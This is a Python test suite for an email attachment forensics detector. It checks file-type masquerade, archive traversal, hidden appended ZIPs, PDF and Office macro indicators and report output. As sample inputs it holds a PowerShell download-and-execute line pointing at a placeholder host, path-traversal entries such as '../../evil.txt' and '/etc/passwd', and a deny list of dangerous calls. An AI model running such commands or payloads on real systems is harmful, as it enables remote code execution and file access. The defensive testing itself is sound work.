"""Phase 8.4 attachment forensics tests. Written, NOT executed by the author; verification is independent."""
import hashlib
import io
import tarfile
import unittest
from types import SimpleNamespace
import zipfile
from email.message import EmailMessage
from unittest import mock

import attachment_forensics as AF
import report

PE = b"MZ" + b"\x90" * 58 + (64).to_bytes(4, "little") + b"PE\x00\x00" + bytes(range(256)) * 4
PDF_PLAIN = b"%PDF-1.4\n1 0 obj << /Type /Catalog >> endobj\ntrailer << /Root 1 0 R >>\n%%EOF"


def make_zip(members, comp=zipfile.ZIP_DEFLATED):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", comp) as z:
        for name, data in members:
            z.writestr(name, data)
    return buf.getvalue()


def make_encrypted_zip(name="secret.txt", payload=b"data"):
    """Stored ZIP whose local header AND central-directory entry carry general-purpose flag bit 0 (encrypted); written by patching the
    bytes because ZipFile.writestr clears the bit. Payload is not actually encrypted (the engine only reads the flag)."""
    b = bytearray(make_zip([(name, payload)], comp=zipfile.ZIP_STORED))
    assert bytes(b[:4]) == b"PK\x03\x04"
    b[6] |= 0x01                                           # local file header flags (offset 6)
    cd = bytes(b).find(b"PK\x01\x02")
    assert cd > 0
    b[cd + 8] |= 0x01                                      # central directory flags (offset 8)
    return bytes(b)


def make_tar(members):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        for name, data in members:
            ti = tarfile.TarInfo(name)
            ti.size = len(data)
            tf.addfile(ti, io.BytesIO(data))
    return buf.getvalue()


def parsed(*atts):
    return {"attachments": [{"filename": n, "size": len(d), "risky": False, "data": d} for n, d in atts]}


def run(*atts, raw=None):
    return AF.analyze(raw=raw, parsed=parsed(*atts))


def subtypes(res):
    return {f["subtype"] for f in res["findings"]}


def find(res, sub):
    return [f for f in res["findings"] if f["subtype"] == sub]


class IdentificationTests(unittest.TestCase):
    def test_signatures(self):
        for data, t in ((PE, "pe"), (PDF_PLAIN, "pdf"), (make_zip([("a.txt", b"x")]), "zip"), (b"{\\rtf1 hi}", "rtf"), (b"\x89PNG\r\n\x1a\n" + b"\0" * 20, "png"), (b"Rar!\x1a\x07\x00" + b"\0" * 8, "rar")):
            self.assertEqual(AF.identify(data, "f")["type"], t)

    def test_text_and_script(self):
        self.assertEqual(AF.identify(b"hello world\n" * 10, "a.txt")["type"], "text")
        self.assertEqual(AF.identify(b"WScript.Echo 1\n", "a.vbs")["type"], "script")
        self.assertEqual(AF.identify(bytes(range(256)) * 4, "x.bin")["type"], "unknown")

    def test_sha256_and_metadata_preserved(self):
        res = run(("Invoice.pdf", PDF_PLAIN))
        a = res["attachments"][0]
        self.assertEqual(a["sha256"], hashlib.sha256(PDF_PLAIN).hexdigest())
        self.assertEqual((a["filename"], a["size"], a["detected_type"]), ("Invoice.pdf", len(PDF_PLAIN), "pdf"))

    def test_declared_mime_from_raw(self):
        m = EmailMessage()
        m["From"], m["To"], m["Subject"] = "a@example.test", "b@example.test", "s"
        m.set_content("x")
        m.add_attachment(PE, maintype="application", subtype="pdf", filename="report.pdf")
        res = AF.analyze(raw=m.as_bytes(), parsed=parsed(("report.pdf", PE)))
        self.assertEqual(res["attachments"][0]["declared_mime"], "application/pdf")
        self.assertIn("mime_signature_mismatch", subtypes(res))
        self.assertEqual(find(res, "mime_signature_mismatch")[0]["severity"], "high")


class MasqueradeTests(unittest.TestCase):
    def test_exe_named_pdf(self):
        res = run(("invoice.pdf", PE))
        f = find(res, "extension_signature_mismatch")[0]
        self.assertEqual(f["severity"], "high")
        self.assertEqual(f["classification"], "confirmed_observation")
        self.assertIn("executable_content", subtypes(res))

    def test_double_extension_and_bidi(self):
        self.assertIn("suspicious_filename", subtypes(run(("invoice.pdf.exe", PE))))
        self.assertIn("suspicious_filename", subtypes(run(("invoice\u202egpj.exe", PE))))

    def test_matching_name_and_type_no_mismatch(self):
        res = run(("a.pdf", PDF_PLAIN), ("b.exe", PE))
        self.assertNotIn("extension_signature_mismatch", subtypes(res))

    def test_benign_text_clean(self):
        res = run(("notes.txt", b"just plain notes\n" * 20))
        self.assertEqual(res["findings"], [])
        self.assertEqual(res["status"], "ok")

    def test_no_attachments(self):
        self.assertEqual(AF.analyze(parsed={"attachments": []})["status"], "not_applicable")
        self.assertEqual(AF.analyze()["status"], "not_applicable")


class ArchiveTests(unittest.TestCase):
    def test_traversal_and_absolute(self):
        res = run(("a.zip", make_zip([("../../evil.txt", b"x"), ("/etc/passwd", b"y"), ("C:\\win.ini", b"z")])))
        self.assertEqual(find(res, "path_traversal")[0]["severity"], "high")
        self.assertIn("absolute_path", subtypes(res))

    def test_executable_member_and_disguised_member(self):
        res = run(("a.zip", make_zip([("setup.exe", PE), ("photo.jpg", PE)])))
        self.assertIn("executable_or_script_members", subtypes(res))
        self.assertIn("member_type_or_size_mismatch", subtypes(res))

    def test_nested_archive_and_depth_limit(self):
        inner = make_zip([("x.exe", PE)])
        res = run(("a.zip", make_zip([("inner.zip", inner)])))
        self.assertIn("nested_archives", subtypes(res))
        self.assertTrue(any(f["member_path"] and "inner.zip" in f["member_path"] for f in res["findings"]))
        deep = b"data"
        for _ in range(AF.MAX_DEPTH + 2):
            deep = make_zip([("n.zip", deep)])
        res = run(("deep.zip", deep))
        self.assertEqual(res["status"], "partial")
        self.assertTrue(any(x.startswith("archive_depth_limit") for x in res["limits_hit"]))

    def test_encrypted_flag(self):
        blob = make_encrypted_zip()
        import struct
        self.assertEqual(struct.unpack("<H", blob[6:8])[0] & 1, 1)                      # local header carries the flag
        cd = blob.find(b"PK\x01\x02")
        self.assertEqual(struct.unpack("<H", blob[cd + 8:cd + 10])[0] & 1, 1)           # central directory carries the flag
        self.assertTrue(zipfile.ZipFile(io.BytesIO(blob)).infolist()[0].flag_bits & 1)
        res = run(("e.zip", blob))
        self.assertIn("encrypted_entries", subtypes(res))
        self.assertEqual(res["status"], "partial")
        self.assertTrue(res["incomplete"])

    def test_compression_ratio(self):
        res = run(("bomb.zip", make_zip([("zeros.bin", b"\0" * (3 * 1024 * 1024))])))
        self.assertIn("suspicious_compression_ratio", subtypes(res))

    def test_zip_hidden_in_comment_is_not_ok(self):
        inner = make_zip([("payload.exe", PE)])
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            z.writestr("readme.txt", b"ordinary")
            z.comment = inner
        res = run(("a.zip", buf.getvalue()))
        self.assertNotEqual(res["status"], "ok")
        self.assertTrue(res["incomplete"])
        self.assertTrue(subtypes(res) & {"hidden_zip_content", "zip_preflight_rejected", "malformed_archive"})
        self.assertTrue(any(x.startswith("zip_preflight_rejected") for x in res["limits_hit"]))
        self.assertEqual(res["attachments"][0]["status"], "unsupported")

    def test_zip_hidden_behind_prefix_in_non_zip_file(self):
        res = run(("doc.pdf", PDF_PLAIN + b"\0" * 64 + make_zip([("x.exe", PE)])))
        self.assertEqual(res["status"], "partial")
        self.assertTrue(subtypes(res) & {"hidden_zip_after_file", "hidden_zip_content", "zip_preflight_rejected", "malformed_archive"})

    def test_pdf_followed_by_valid_zip(self):
        zdata = make_zip([("payload.exe", PE), ("note.txt", b"hi")])
        for name in ("invoice.pdf", "invoice.bin"):               # signature-based, not extension-based
            res = run((name, PDF_PLAIN + zdata))
            a = res["attachments"][0]
            self.assertEqual(a["detected_type"], "pdf")
            self.assertEqual(res["status"], "partial")
            self.assertTrue(res["incomplete"])
            self.assertEqual(a["status"], "unsupported")
            f = find(res, "hidden_zip_after_file")[0]
            self.assertEqual(f["severity"], "high")
            self.assertEqual(f["classification"], "suspicious_indicator")
            self.assertEqual(f["observed"]["container_type"], "pdf")
            self.assertEqual(f["observed"]["prefix_length"], len(PDF_PLAIN))
            self.assertTrue(f["observed"]["local_header_at_offset"])
            self.assertTrue(f["observed"]["pdf_eof_marker_before_zip"])
            self.assertTrue(any(x.startswith("hidden_zip_after_file") for x in res["limits_hit"]))
            self.assertTrue(any("NOT inspected" in x for x in f["limitations"]))

    def test_appended_zip_skips_af_detailed_zip_analysis(self):
        """Verifies only the attachment-forensics parser path: AF's own zipfile reference is proxied, while antivirus_scan keeps the real
        zipfile module so its existing preflight (which may build a ZipFile internally) runs normally."""
        data = PDF_PLAIN + make_zip([("a.txt", b"hello")])        # built before AF.zipfile is proxied
        parser_zipfile = SimpleNamespace(ZipFile=mock.Mock(side_effect=AssertionError("AF parser must not build ZipFile")))
        with mock.patch.object(AF, "zipfile", parser_zipfile):
            res = run(("a.pdf", data))
        parser_zipfile.ZipFile.assert_not_called()
        self.assertEqual(res["status"], "partial")
        self.assertIn("hidden_zip_after_file", subtypes(res))
        self.assertNotIn("zip_preflight_rejected", subtypes(res))
        self.assertFalse(find(res, "nested_archives"))            # no detailed member analysis happened

    def test_helper_facts_and_negatives(self):
        data = PDF_PLAIN + make_zip([("a.txt", b"hello")])
        facts = AF._hidden_zip_after_file(data, AF.identify(data, "a.pdf"))
        self.assertEqual(facts["prefix_length"], len(PDF_PLAIN))
        self.assertIsNone(AF._hidden_zip_after_file(PDF_PLAIN, AF.identify(PDF_PLAIN, "a.pdf")))                       # plain PDF
        z = make_zip([("a.txt", b"hello")])
        self.assertIsNone(AF._hidden_zip_after_file(z, AF.identify(z, "a.zip")))                                       # ordinary ZIP
        self.assertEqual(run(("a.pdf", PDF_PLAIN))["status"], "ok")

    def test_legitimate_self_extracting_zip_compatibility(self):
        data = PE + make_zip([("setup.txt", b"hello")])
        ident = AF.identify(data, "setup.exe")
        self.assertEqual(ident["type"], "pe")
        self.assertIsNone(AF._hidden_zip_after_file(data, ident))                      # executable stub + ZIP is never judged by the appended-ZIP rule
        res = run(("setup.exe", data))
        self.assertNotIn("hidden_zip_after_file", subtypes(res))
        self.assertIn("executable_content", subtypes(res))                              # still reported as an executable
        if AF._zip_preflight(data) is None:                                             # validator accepts this SFX layout: behaviour unchanged
            self.assertNotIn("zip_preflight_rejected", " ".join(res["limits_hit"]))
        else:                                                                           # validator rejects it: reported, never complete
            self.assertEqual(res["status"], "partial")

    def test_appended_zip_with_validator_unavailable_fails_closed(self):
        data = PDF_PLAIN + make_zip([("a.txt", b"hello")])
        with mock.patch.object(AF, "_av", None):
            res = run(("a.pdf", data))
        self.assertEqual(res["status"], "partial")

    def test_clean_zip_still_passes_preflight(self):
        res = run(("a.zip", make_zip([("a.txt", b"hello")])))
        self.assertEqual(res["status"], "ok")
        self.assertEqual(res["findings"], [])

    def test_preflight_unavailable_fails_closed(self):
        with mock.patch.object(AF, "_av", None):
            res = run(("a.zip", make_zip([("a.txt", b"hello")])))
            plain = run(("a.txt", b"plain text\n" * 5))
        self.assertEqual(res["status"], "partial")
        self.assertEqual(plain["status"], "ok")

    def test_preflight_runs_before_zipfile(self):
        data = make_zip([("a.txt", b"hello")])                   # built before ZipFile is patched
        with mock.patch.object(AF, "_zip_preflight", return_value="malformed ZIP structure (test)"), mock.patch.object(AF.zipfile, "ZipFile", side_effect=AssertionError("parsed")):
            res = run(("a.zip", data))
        self.assertEqual(res["status"], "partial")

    def test_tar_identified_and_partial(self):
        for name in ("data.tar", "data.bin"):
            res = run((name, make_tar([("notes.txt", b"ordinary text file\n" * 5)])))
            a = res["attachments"][0]
            self.assertEqual(a["detected_type"], "tar")
            self.assertIn("ustar", a["signature_basis"])
            self.assertEqual(res["status"], "partial")
            self.assertTrue(res["incomplete"])
            f = find(res, "unsupported_archive_format")[0]
            self.assertEqual(f["classification"], "unsupported_inspection")
            self.assertIn("NOT inspected", f["explanation"])

    def test_plain_text_is_not_tar(self):
        self.assertEqual(AF.identify(b"ustar is a word\n" * 100, "a.txt")["type"], "text")

    def test_malformed_zip_is_explicit(self):
        res = run(("bad.zip", b"PK\x03\x04" + b"garbage" * 20))
        self.assertIn("malformed_archive", subtypes(res))
        self.assertEqual(res["status"], "partial")

    def test_entry_count_limit(self):
        with mock.patch.object(AF, "MAX_ENTRIES", 5):
            res = run(("many.zip", make_zip([("f%d.txt" % i, b"x") for i in range(20)])))
        self.assertIn("excessive_entries", subtypes(res))
        self.assertEqual(res["status"], "partial")

    def test_decompression_budget(self):
        inner = make_zip([("a.txt", b"x" * 1000)])
        with mock.patch.object(AF, "MAX_TOTAL_DECOMPRESS", 10):
            res = run(("a.zip", make_zip([("inner.zip", inner)])))
        self.assertIn("decompression_budget_limit", res["limits_hit"])
        self.assertEqual(res["status"], "partial")

    def test_unsupported_formats_are_gaps_not_clean(self):
        for data in (b"Rar!\x1a\x07\x00" + b"\0" * 20, b"7z\xbc\xaf\x27\x1c" + b"\0" * 20):
            res = run(("a.bin", data))
            self.assertEqual(res["status"], "partial")
            self.assertEqual(find(res, "unsupported_archive_format")[0]["classification"], "unsupported_inspection")


class DocumentTests(unittest.TestCase):
    def test_pdf_active_content(self):
        pdf = b"%PDF-1.4\n1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >> endobj"
        f = find(run(("a.pdf", pdf)), "pdf_active_content")[0]
        self.assertEqual(f["severity"], "high")
        self.assertEqual(f["classification"], "suspicious_indicator")

    def test_pdf_name_obfuscation(self):
        pdf = b"%PDF-1.4\n1 0 obj << /J#61vaScript (x) >> endobj"
        f = find(run(("a.pdf", pdf)), "pdf_active_content")[0]
        self.assertTrue(any("obfuscation" in i["label"] for i in f["indicators"]))

    def test_pdf_embedded_launch_and_encrypt(self):
        res = run(("a.pdf", b"%PDF-1.4\n<< /Launch /EmbeddedFile /Encrypt >>"))
        self.assertIn("pdf_encrypted", subtypes(res))
        self.assertEqual(res["status"], "partial")

    def test_plain_pdf_clean(self):
        self.assertEqual(run(("a.pdf", PDF_PLAIN))["findings"], [])

    def test_docm_macro_and_external_template(self):
        rels = b'<Relationships><Relationship Id="r1" Type="http://x/relationships/attachedTemplate" Target="http://evil.example.test/t.dotm" TargetMode="External"/></Relationships>'
        z = make_zip([("[Content_Types].xml", b'<Types>macroEnabled</Types>'), ("word/document.xml", b"<w/>"), ("word/vbaProject.bin", b"\xd0\xcf\x11\xe0"), ("word/_rels/document.xml.rels", rels)])
        res = run(("a.docm", z))
        self.assertEqual(res["attachments"][0]["detected_type"], "docx")
        self.assertEqual(find(res, "ooxml_macro")[0]["severity"], "high")
        f = find(res, "ooxml_external_relationships")[0]
        self.assertEqual(f["observed"]["relationships"][0]["host"], "evil.example.test")
        self.assertNotIn("/t.dotm", repr(f["observed"]))              # host only, no path

    def test_docx_without_macro_is_clean(self):
        z = make_zip([("[Content_Types].xml", b"<Types/>"), ("word/document.xml", b"<w/>")])
        self.assertEqual(run(("a.docx", z))["findings"], [])

    def test_docx_extension_on_plain_zip_is_mismatch(self):
        self.assertIn("extension_signature_mismatch", subtypes(run(("a.docx", make_zip([("x.txt", b"x")])))))

    def test_legacy_office_and_rtf(self):
        ole = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\0" * 64 + b"_VBA_PROJECT AutoOpen"
        self.assertIn("legacy_office_macro_indicator", subtypes(run(("a.doc", ole))))
        self.assertIn("rtf_embedded_object", subtypes(run(("a.rtf", b"{\\rtf1 {\\object\\objemb{\\*\\objdata 00}}}"))))


class ScriptTests(unittest.TestCase):
    def test_obfuscated_powershell(self):
        ps = b"powershell -enc AAAA; IEX (New-Object Net.WebClient).DownloadString('http://x.example.test/a')"
        f = find(run(("run.ps1", ps)), "script_content")[0]
        self.assertIn(f["severity"], ("medium", "high"))
        self.assertEqual(f["classification"], "suspicious_indicator")

    def test_plain_script_is_observation_only(self):
        f = find(run(("a.js", b"var x = 1;\nconsole.log(x);\n")), "script_content")[0]
        self.assertEqual(f["classification"], "confirmed_observation")
        self.assertEqual(f["severity"], "low")

    def test_scripts_never_executed_flag(self):
        for f in run(("a.vbs", b"WScript.Echo 1"))["findings"]:
            self.assertFalse(f["provenance"]["executed_content"])


class RobustnessTests(unittest.TestCase):
    def test_skipped_attachment_is_gap(self):
        res = AF.analyze(parsed={"attachments": [{"filename": "big.zip", "size": 99, "data": b"", "skipped": "attachment_too_large"}]})
        self.assertEqual(res["status"], "partial")
        self.assertIsNone(res["attachments"][0]["sha256"])
        self.assertEqual(find(res, "attachment_not_inspected")[0]["classification"], "unsupported_inspection")

    def test_oversized_attachment(self):
        with mock.patch.object(AF, "MAX_ATTACH_BYTES", 10):
            res = run(("a.bin", b"x" * 100))
        self.assertEqual(res["status"], "partial")

    def test_one_failure_does_not_stop_others(self):
        real = AF._inspect_bytes
        def boom(cx, data, name, *a, **k):
            if name == "bad.pdf":
                raise RuntimeError("x")
            return real(cx, data, name, *a, **k)
        with mock.patch.object(AF, "_inspect_bytes", side_effect=boom):
            res = run(("bad.pdf", PDF_PLAIN), ("ok.exe", PE))
        self.assertEqual([a["status"] for a in res["attachments"]][0], "failed")
        self.assertIn("executable_content", subtypes(res))
        self.assertEqual(res["status"], "partial")

    def test_garbage_input_never_raises(self):
        for p in ({"attachments": "bad"}, {"attachments": [None, 1, {"filename": None, "data": "str"}]}, "x", None):
            self.assertIn(AF.analyze(raw=b"\xff\x00", parsed=p)["status"], ("ok", "partial", "failed", "not_applicable"))

    def test_attachment_limit(self):
        with mock.patch.object(AF, "MAX_ATTACHMENTS", 2):
            res = run(*[("f%d.txt" % i, b"text here\n" * 5) for i in range(5)])
        self.assertIn("attachment_limit", res["limits_hit"])
        self.assertEqual(res["status"], "partial")

    def test_findings_cap(self):
        with mock.patch.object(AF, "MAX_FINDINGS", 2):
            res = run(*[("a%d.pdf" % i, PE) for i in range(5)])
        self.assertEqual(len(res["findings"]), 2)
        self.assertIn("findings_limit", res["limits_hit"])

    def test_deterministic_ids(self):
        a, b = run(("x.pdf", PE), ("y.zip", make_zip([("../a", b"x")]))), run(("x.pdf", PE), ("y.zip", make_zip([("../a", b"x")])))
        self.assertEqual([(f["evidence_id"], f["subtype"]) for f in a["findings"]], [(f["evidence_id"], f["subtype"]) for f in b["findings"]])
        self.assertEqual([f["evidence_id"] for f in a["findings"]], ["AF%d" % i for i in range(1, len(a["findings"]) + 1)])


class EvidenceReportIntegrationTests(unittest.TestCase):
    def setUp(self):
        self.res = run(("invoice.pdf", PE), ("e.zip", b"PK\x03\x04" + b"junk" * 10))

    def test_finding_structure(self):
        for f in self.res["findings"]:
            for k in ("evidence_id", "category", "classification", "severity", "confidence", "attachment", "observed", "inferred", "explanation", "observed_utc", "provenance", "limitations"):
                self.assertIn(k, f)
            self.assertIn(f["classification"], ("confirmed_observation", "suspicious_indicator", "unsupported_inspection"))
            self.assertFalse(f["provenance"]["extracted_to_disk"])
        self.assertEqual(self.res["findings"][0]["attachment"]["sha256"], hashlib.sha256(PE).hexdigest())

    def test_report(self):
        md = "\n".join(report.attachment_forensics_md({"attachment_forensics": self.res}))
        self.assertIn("Attachment forensics (Phase 8.4)", md)
        self.assertIn("Incomplete", md)
        self.assertEqual(report.attachment_forensics_md({}), [])
        self.assertEqual(report.attachment_forensics_md({"attachment_forensics": {"status": "not_applicable"}}), [])
        self.assertEqual(report.attachment_forensics_md({"attachment_forensics": "junk"}), [])

    def test_report_escaping(self):
        res = run(("a|b`c.exe", PE))
        md = "\n".join(report.attachment_forensics_md({"attachment_forensics": res}))
        self.assertNotIn("a|b`c", md)

    def test_failed_state_in_report_and_evidence(self):
        import investigation_agent as ia
        md = "\n".join(report.attachment_forensics_md({"attachment_forensics": AF.failure_result("Boom")}))
        self.assertIn("not a clean result", md)
        reg, fnd = ia.build_scan_evidence({"scan_id": ia.scan_id_for(b"x"), "attachment_forensics": AF.failure_result("Boom")})
        self.assertTrue([e for e in reg if e["type"] == "AF" and e["status"] == "failed"])
        self.assertTrue([f for f in fnd if f["kind"] == "uncertain"])

    def test_evidence_builder_valid_register(self):
        import investigation_agent as ia
        sid = ia.scan_id_for(b"x")
        reg, fnd = ia.build_scan_evidence({"scan_id": sid, "attachment_forensics": self.res})
        self.assertTrue([e for e in reg if e["type"] == "AF"])
        self.assertTrue([f for f in fnd if f["kind"] == "suspicious"])
        self.assertTrue([f for f in fnd if f["kind"] == "uncertain"])      # partial -> uncertainty
        self.assertEqual(ia.validate_scan_register({"scan_id": sid, "evidence_register": reg, "scan_findings": fnd}), [])

    def test_af_evidence_is_appended_after_existing_evidence(self):
        import investigation_agent as ia
        base = {"scan_id": ia.scan_id_for(b"x")}
        without, _ = ia.build_scan_evidence(dict(base))
        withaf, _ = ia.build_scan_evidence(dict(base, attachment_forensics=self.res))
        self.assertEqual([e["id"] for e in withaf[:len(without)]], [e["id"] for e in without])
        self.assertTrue(all(e["type"] == "AF" for e in withaf[len(without):]))

    def test_no_evidence_when_absent_or_clean(self):
        import investigation_agent as ia
        for af in (AF.analyze(), run(("n.txt", b"plain text\n" * 5))):
            reg, _ = ia.build_scan_evidence({"scan_id": ia.scan_id_for(b"x"), "attachment_forensics": af})
            self.assertFalse([e for e in reg if e["type"] == "AF"])

    def test_analyzer_integration_and_no_score_change(self):
        import analyzer
        m = EmailMessage()
        m["From"], m["To"], m["Subject"] = "a@example.test", "b@example.test", "s"
        m.set_content("see attached")
        m.add_attachment(PE, maintype="application", subtype="octet-stream", filename="invoice.pdf.exe")
        raw = m.as_bytes()
        a = analyzer.analyze_email(raw, "t.eml")
        self.assertIn("attachment_forensics", a)
        self.assertIn("html_smuggling", a)
        self.assertIn("qr_phishing", a)
        self.assertGreater(a["attachment_forensics"]["finding_count"], 0)
        with mock.patch.object(AF, "analyze", return_value=AF.analyze()):
            b = analyzer.analyze_email(raw, "t.eml")
        self.assertEqual(a["score"], b["score"])

    def test_detector_failure_is_not_clean(self):
        import analyzer
        with mock.patch.object(AF, "_analyze", side_effect=RuntimeError("x")):
            res = analyzer.analyze_email(b"From: a@example.test\r\nSubject: s\r\n\r\nhi", "t.eml")
        self.assertEqual(res["attachment_forensics"]["status"], "failed")


class SourceSafetyTests(unittest.TestCase):
    def test_no_dangerous_calls(self):
        src = open(AF.__file__, encoding="utf-8").read()
        for bad in ("subprocess", "os.system", "webbrowser", "urlopen", "requests", "socket", "tempfile", "extractall", "eval(", "exec("):
            self.assertNotIn(bad, src.replace("urlsplit", ""), bad)


if __name__ == "__main__":
    unittest.main()
